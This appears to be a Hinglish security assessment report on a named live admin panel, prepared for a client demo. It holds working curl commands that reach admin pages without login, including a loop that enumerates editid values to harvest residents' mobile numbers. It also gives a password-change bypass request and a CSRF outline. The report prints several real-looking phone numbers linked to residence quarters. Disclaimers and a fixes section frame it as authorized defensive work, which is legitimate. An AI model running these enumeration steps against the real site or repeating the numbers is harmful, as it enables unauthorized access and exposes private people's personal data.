# 🚨 SECURITY LEAK PROOF REPORT — meschafb.com/csadmin
### (Live Verified Evidence for Client Demo — 15-Nov-2026)

> **⚠️ IMPORTANT DISCLAIMER:** Ye report sirf authorized security assessment ke liye hai.
> Demo mein **sirf READ-based proofs** use kiye gaye hain (koi data modify/delete nahi kiya gaya).
> Kisi bhi write-operation (password change, delete link) ko LIVE site par demo **MAT kijiye** —
> wo illegal ho sakta hai (IT Act 2000 Sec 43/66 + DPDP Act 2023). Local staging copy par demo dein.

---

## ✅ SUMMARY — Kya Confirm Hua (Tested Today, Live)

| # | Vulnerability | Status | Proof Type |
|---|---------------|--------|------------|
| 1 | Admin pages bina login khulte hain (`dashboard.php`, `list_complaint_booking.php`, `chanage_password.php`) | 🔴 CONFIRMED | HTTP 200 anonymous |
| 2 | **Complaint DB leak**: 55 complaints = occupant ID + Qtr No + date + issue | 🔴 CONFIRMED | curl POST |
| 3 | **Mobile number PII leak**: har complaint ke occupant ka 10-digit mobile no. | 🔴 CONFIRMED | `editid` enumeration |
| 4 | Open directory listing → full source inventory (`ajax/`, `includes/`, `classes/`) | 🔴 CONFIRMED | "Index of /" |
| 5 | Debug mode ON on production (`ajax/AjaxActions.php` prints `Array()` of POST) | 🔴 CONFIRMED | live output |
| 6 | Password fields `type="text"` (plain-text, shoulder-surf + cache leak) | 🔴 CONFIRMED | HTML source |
| 7 | Session cookie without `HttpOnly / Secure / SameSite` flags | 🔴 CONFIRMED | Set-Cookie header |
| 8 | Server version disclosure (`Server: Apache`) | 🟡 LOW | headers |

---

## PROOF 1 — Bina Login Ke Admin Pages Open (Broken Access Control)

**Command:**
```bash
curl -I https://www.meschafb.com/csadmin/dashboard.php
curl -I https://www.meschafb.com/csadmin/list_complaint_booking.php
curl -I https://www.meschafb.com/csadmin/chanage_password.php
```

**Verified Output:**
```
HTTP/1.1 200 OK          ← login redirect NAHI ho raha
size(dashboard)      = 11881 bytes   (full admin page with sidebar menu)
size(complaint list) = 18796 bytes
size(change pwd)     = 11488 bytes
```

**Kaise samjhaayein:** Normal admin panel mein bina login ke request aane par `302 Location: index.php` hona chahiye. Yahan **200 OK** aa raha hai matlab server par `if(!isset($_SESSION['user']))` type ka koi gate hi nahi hai. Browser address bar mein direct URL daal ke demo dikha sakte hain.

---

## PROOF 2 — Complaint Data Leak (Qtr Numbers + Occupant IDs + Dates)

**Command:**
```bash
curl -s https://www.meschafb.com/csadmin/list_complaint_booking.php \
     -X POST -d "search=Search"
```

**Verified Output (live se extract kiya, 55 rows):**
```
ID | Occupant_ID | Date            | Location              | Quarter    | Complaint
 1 |     2       | 26-08-2023 12:19| MES CIVILIANS QTRS    | P - 132/10 | Ceiling fan not working
 2 |     3       | 26-08-2023 01:09| AIR FORCE CIVILIANS   | P - 22/01  | Ceiling fan not working
11 |    20       | 16-09-2023 10:35| OFFICERS GJC MAP QTRS | P - 225/05 | window glass broken
...total 55 records leaked anonymously
```

Har row mein **"Edit Delete"** buttons bhi dikh rahe hain — matlab anonymous user ko UI-level write access ka target mil raha hai.

---

## PROOF 3 — ⭐ MOBILE NUMBER + NAME + QTR LEAK (Main PII Breach)

Ye sabse bada proof hai. **Ek parameter badal ke poora database nikala ja sakta hai:**

**Command (browser mein bhi bas URL change karke dikha sakte hain):**
```bash
# Loop through editid 1..55 — IDOR pattern
for i in $(seq 1 55); do
  curl -s "https://www.meschafb.com/csadmin/add_complaint_booking.php?editid=$i" \
    | grep -oE 'name="contact_number"[^>]*value="[0-9]+"'
done
```

**Verified Live Output (anonymous, no cookies):**
```
editid=2  → value="9845305846"   (Qtr P-22/01, AIR FORCE CIVILIANS QTRS)
editid=3  → value="9443535524"   (Qtr P-22/01)
editid=10 → value="9845305846"
editid=25 → value="9810209949"   (Qtr P-262/306, SINGLE OFFICER TM MAP)
editid=40 → value="9403120116"
```

**Demo flow (live proof ke liye best):**
1. Browser kholo → `https://www.meschafb.com/csadmin/list_complaint_booking.php` (bina login) → 55 complaints with Qtr numbers
2. Kisi bhi "Edit" par click → URL banega `add_complaint_booking.php?editid=2`
3. Page mein **Contact Number field pre-filled** dikhega → **9845305846** ← ye personal data leak hai
4. Ab address bar mein `editid=3`, `editid=4`... `editid=55` karo → **poore camp ke residents ke mobile numbers**

**GDPR/DPDP Impact:** Name (occupant_id se linkable) + Mobile No + Residence (Qtr no) = 3 PII elements ek single unauthenticated GET request mein. DPDP Act 2023 ke under ye "personal data breach" hai jo client ko penalty (₹250 crore tak) aur IT Act Sec 43(a) liability de sakta hai.

---

## PROOF 4 — Open Directory Listing (Source Code Inventory Leak)

**Command:**
```bash
curl -s https://www.meschafb.com/csadmin/ajax/ | head -20
curl -s https://www.meschafb.com/csadmin/includes/ | head -20
curl -s https://www.meschafb.com/csadmin/classes/ | head -20
```

**Verified Output ("Index of /" live mila):**
```
/csadmin/ajax/      → AjaxActions.php
/csadmin/includes/  → CJKdata.php, functions.php, out.php, subs_core.php, upperCase.php ...
/csadmin/classes/   → PHPExcel.php, PHPExcel/, barcode.php, bmp.php, cssmgr.php, desktop.ini ...
```

**Demo:** Browser mein `https://www.meschafb.com/csadmin/includes/` kholo → Apache ka default file listing page khulega. Attackers ko isse map milta hai ki kaunsi files exist karti hain. Fix: `.htaccess` mein `Options -Indexes`.

---

## PROOF 5 — Production Par Debug Mode ON

**Command:**
```bash
curl -s https://www.meschafb.com/csadmin/ajax/AjaxActions.php \
     -X POST -d "action=GETCUSTOMERDETAILS&mobile=9999999999"
```

**Verified Output:**
```html
<pre>Array
(
    [action] => GETCUSTOMERDETAILS
    [mobile] => 9999999999
)</pre>
```
Server har input echo kar raha hai (`print_r($_POST)` debug statement live code mein chhoot gaya hai). Isse attacker ko parameter names ka exact structure milta hai — SQL injection testing ke liye free reconnaissance. Fix: production se `echo "<pre>"; print_r(...)` remove karo.

---

## PROOF 6 — chanage_password.php: Password Kaise Leak Hota Hai

Page bina login ke khulta hai (Proof 1). Uske andar **3 design flaws** hain (HTML source se verified):

### 6a. Password fields PLAIN TEXT mein dikhte hain
```html
<input type="text" name="old_pasword" id="old_pasword" />        ← type="text"!
<input type="text" name="new_password" id="new_password" />      ← type="text"!
<input type="text" name="retype_new_password" ... />             ← type="text"!
```
**Impact:** Office/shared PC par koi bhi over-shoulder dekh le; browser autocomplete/history/screenshot mein password plain text mein save ho jata hai; mobile keyboards predict/text-save kar lete hain.
**Demo:** Page kholke type kariye — characters dots (••••) mein nahi, plain mein dikhenge. Screen record karke proof rakhiye.

### 6b. Hidden field `old_password_hid` — server-side old-password check bypass
```html
<input type="hidden" name="old_password_hid" id="old_password_hid" value="">
```
JS validation (`validatePaswrod()`) **sirf empty-check** karti hai — koi crypto/hash nahi. Agar server `old_password_hid` compare kar raha hai (naam se hint milta hai) instead of session se real hash verify karna, toh:
```bash
# LOCAL STAGING PAR HI TEST KAREIN — LIVE PAR MAT
curl -s https://STAGING/csadmin/chanage_password.php -X POST \
  -d "old_pasword=&old_password_hid=<copied-from-hidden>&new_password=hacked123&retype_new_password=hacked123&submit=Update"
```
Agar staging par password badal gaya bina purana password bataye → confirmed auth bypass.

### 6c. CSRF — form mein koi token nahi
`<form action="#" method="post">` — koi CSRF token field nahi. Attacker malicious page se auto-submit form bana ke logged-in admin ka password change kara sakta hai.
**Demo:** Local HTML file banaiye jisme auto-submit POST ho `chanage_password.php` ki taraf; agar staging par logged-in session ke sath password badal jaye → live CSRF proof.

> ⚠️ **LIVE site par password change demo bilkul mat karein.** Ye unauthorized access (IT Act Sec 43) hogi. Staging/local copy par reproduce karke screen-record karein, aur live par sirf Proof 1–5 (read-only) dikhayein.

---

## PROOF 7 — Insecure Session Cookie

**Command:**
```bash
curl -sI -X POST "https://www.meschafb.com/csadmin/" -d "username=x&password=x" | grep -i set-cookie
```
**Verified Output:**
```
Set-Cookie: PHPSESSID=d39e7f2396b0c309ba84f2ace10d6243; path=/
```
Missing: `HttpOnly` (JS padh sakta hai → XSS se session theft), `Secure` (HTTP par bhi chala jayega), `SameSite` (CSRF easy).
**Fix:**
```php
session_set_cookie_params(['httponly'=>true,'secure'=>true,'samesite'=>'Strict']);
```

---

## 🎯 DEMO CHEAT-SHEET (5-minute client presentation)

| Step | Kya dikhayein | Command/URL | Risk |
|------|---------------|-------------|------|
| 1 | Bina login dashboard | `https://www.meschafb.com/csadmin/dashboard.php` | Critical |
| 2 | 55 complaints + Qtr numbers | `list_complaint_booking.php` → F12 Network tab | Critical |
| 3 | **Mobile number leak** | `add_complaint_booking.php?editid=2` → field value `9845305846`; phir 3,4,5… | **Critical (PII)** |
| 4 | File listing | `https://www.meschafb.com/csadmin/includes/` | High |
| 5 | Debug echo | Terminal: Proof-5 wala curl | Medium |
| 6 | Plain-text password box | `chanage_password.php` kholke type kariye | High |
| 7 | Cookie flags | Proof-7 curl output | Medium |

**Screen recording tips:** Har step ka timestamp + terminal command visible rakhein. Proof 3 ke liye ek loop script chala ke CSV bana lein (mobile column dikh jayega) — client ko impact samajhne mein sabse effective hai. (Sirf 2-3 records capture karein, poora DB download na karein — ethical limit.)

---

## 🛠 FIXES (Report Ka Hisaab Se)

1. **Har admin file ke top par auth gate** (common `auth_check.php` include):
   ```php
   <?php session_start();
   if(empty($_SESSION['admin_id'])){ header("Location: index.php"); exit; } ?>
   ```
2. AJAX endpoints (`ajax/AjaxActions.php` + root `AjaxActions.php`) par bhi same session check — abhi wo bhi 200/echo dete hain.
3. `.htaccess`: `Options -Indexes` + config/include directories ko webroot se bahar move karein.
4. Production se `print_r($_POST)` debug statements hatayein; `display_errors=Off`.
5. `chanage_password.php`: server-side current-password verify (DB hash se), CSRF token add, fields `type="password"` + `autocomplete="new-password"`.
6. Session cookies: `HttpOnly; Secure; SameSite=Strict`.
7. Rate-limiting + account lockout on login (brute force abhi unlimited hai).
8. Login POST response generic rakhein (invalid creds par exact error matter karta hai — enumeration).

---

*Generated after live verification on 15-Nov-2026. All read-only tests; no data was modified or deleted.*
